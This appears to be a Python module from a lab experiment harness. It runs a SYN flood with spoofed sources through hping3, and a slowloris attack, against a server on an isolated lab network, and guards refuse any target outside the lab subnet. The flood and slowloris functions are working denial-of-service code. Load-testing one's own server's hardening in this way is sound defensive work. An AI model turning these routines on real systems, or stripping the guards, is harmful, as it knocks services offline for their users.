"""E7 attack driver. Runs inside the attacker container, against the lab server only.

Owner: Member B directs E7; Member C maintains this driver for the harness.

SECURITY RULE (CLAUDE.md): attack tooling may target only containers on the isolated lab
network. This module enforces that in code, not just by convention:

  * the target address must be inside the lab subnet (172.30.0.0/16);
  * the host it runs on must have no default route (so it cannot reach anything outside the
    lab even if a target were wrong).

If either check fails it refuses and exits non-zero before sending a single packet. It is meant
to be started by the harness as `docker compose exec attacker python -m experiments.attack ...`;
the attacker container has only CAP_NET_RAW, is on an internal network and has no route out
(labnet/verify.sh proves this before a session). It writes a small JSON report of what it did.

Two modes, both standard overload tests of a server's hardening:
  * synflood: SYN packets to the listen port from spoofed lab-subnet sources (hping3). The
    handshake never completes, so the application never sees these; the defence is the kernel's
    SYN cookies (net.ipv4.tcp_syncookies). E7 compares the server with cookies off and on.
  * slowloris: many TCP connections opened and then held without completing a protocol frame.
    The defence is the read/idle timeouts plus the per-IP connection limit; E7 compares a strict
    per-IP limit (which also hits the shared-IP NAT group) against per-session limits.
"""

from __future__ import annotations

import argparse
import ipaddress
import json
import random
import socket
import struct
import subprocess
import sys
import time

# The lab's address space (labnet/compose.yaml: every subnet is 172.30.x). Nothing outside it
# may ever be a target. This is the whole point of the module.
LAB_SUBNET = ipaddress.ip_network("172.30.0.0/16")
EXAM_PORT = 9000


class Refused(Exception):
    """A safety check failed; nothing was sent."""


def _require_lab_target(target: str) -> ipaddress.IPv4Address:
    try:
        address = ipaddress.ip_address(target)
    except ValueError as exc:
        raise Refused(f"target {target!r} is not an IP address") from exc
    if address not in LAB_SUBNET:
        # The guard that makes this tool safe: refuse anything but the isolated lab.
        raise Refused(f"target {address} is not in the lab subnet {LAB_SUBNET}; refusing")
    return address


def _require_isolated() -> None:
    # A default route would mean this host can reach outside the lab. Refuse if one exists, so a
    # misconfigured container can never turn this into an attack on a real network.
    out = subprocess.run(["ip", "route", "show", "default"], capture_output=True, text=True)
    if out.stdout.strip():
        raise Refused(f"this host has a default route ({out.stdout.strip()}); refusing to attack")


def _lab_source() -> str:
    """A random source address inside the lab subnet, for spoofing. It never leaves the lab."""
    # 172.30.<group>.<host>, host >= 2 to stay clear of network and router addresses.
    return f"172.30.{random.choice([1, 10, 20, 30])}.{random.randint(2, 254)}"


def syn_flood(target: str, port: int, duration_s: float, rate_pps: int) -> dict:
    """Spoofed-source SYN flood with hping3, for duration_s. Sources stay in the lab subnet."""
    deadline = time.time() + duration_s
    bursts, spoofed = 0, []
    # -i controls the gap between packets; 0 pps means "as fast as hping3 sends" (-i u100).
    gap = f"u{max(1, int(1_000_000 / rate_pps))}" if rate_pps else "u100"
    per_burst = max(1, (rate_pps or 2000) // 4)  # re-spoof the source four times a second
    while time.time() < deadline:
        source = _lab_source()
        spoofed.append(source)
        remaining = max(1, int(deadline - time.time()))
        subprocess.run(
            ["hping3", "-S", "-p", str(port), "--spoof", source,
             "-c", str(per_burst), "-i", gap, target],
            capture_output=True, text=True, timeout=remaining + 5, check=False,
        )
        bursts += 1
    return {
        "mode": "synflood", "target": target, "port": port,
        "duration_s": duration_s, "bursts": bursts,
        "syns_sent_estimate": bursts * per_burst,
        "distinct_spoofed_sources": len(set(spoofed)),
    }


def slowloris(target: str, port: int, duration_s: float, connections: int) -> dict:
    """Open many connections and hold them without finishing a frame, for duration_s."""
    held: list[socket.socket] = []
    for _ in range(connections):
        try:
            sock = socket.create_connection((target, port), timeout=2)
        except OSError:
            # The server (or its per-IP limit) refused this one; that is a result, not an error.
            break
        # The protocol is a 4-byte big-endian length then that many JSON bytes. Announce a body
        # and never send it: the connection sits in the server's first-frame/read timeout.
        try:
            sock.sendall(struct.pack(">I", 1_000_000))
        except OSError:
            sock.close()
            break
        held.append(sock)
    opened = len(held)
    deadline = time.time() + duration_s
    while time.time() < deadline:
        for sock in held:
            try:
                sock.sendall(b"\x00")  # one byte, slowly, to look alive
            except OSError:
                pass
        time.sleep(5)
    for sock in held:
        sock.close()
    return {
        "mode": "slowloris", "target": target, "port": port,
        "duration_s": duration_s, "connections_requested": connections,
        "connections_held": opened,
    }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="E7 attack driver (lab network only)")
    parser.add_argument("--target", required=True, help="lab server address (must be 172.30.x)")
    parser.add_argument("--port", type=int, default=EXAM_PORT)
    parser.add_argument("--mode", required=True, choices=["synflood", "slowloris"])
    parser.add_argument("--duration", type=float, required=True)
    parser.add_argument("--rate-pps", type=int, default=0, help="synflood pacing; 0 = fast")
    parser.add_argument("--connections", type=int, default=0, help="slowloris connections")
    parser.add_argument("--out", help="write the report JSON here")
    args = parser.parse_args(argv)

    try:
        _require_lab_target(args.target)
        _require_isolated()
    except Refused as exc:
        print(f"REFUSED: {exc}", file=sys.stderr)
        return 2

    started = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    if args.mode == "synflood":
        report = syn_flood(args.target, args.port, args.duration, args.rate_pps)
    else:
        report = slowloris(args.target, args.port, args.duration, args.connections)
    report["started"] = started
    report["ended"] = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    text = json.dumps(report, indent=2)
    if args.out:
        with open(args.out, "w", encoding="utf-8") as file:
            file.write(text)
    print(text)
    return 0


if __name__ == "__main__":
    sys.exit(main())
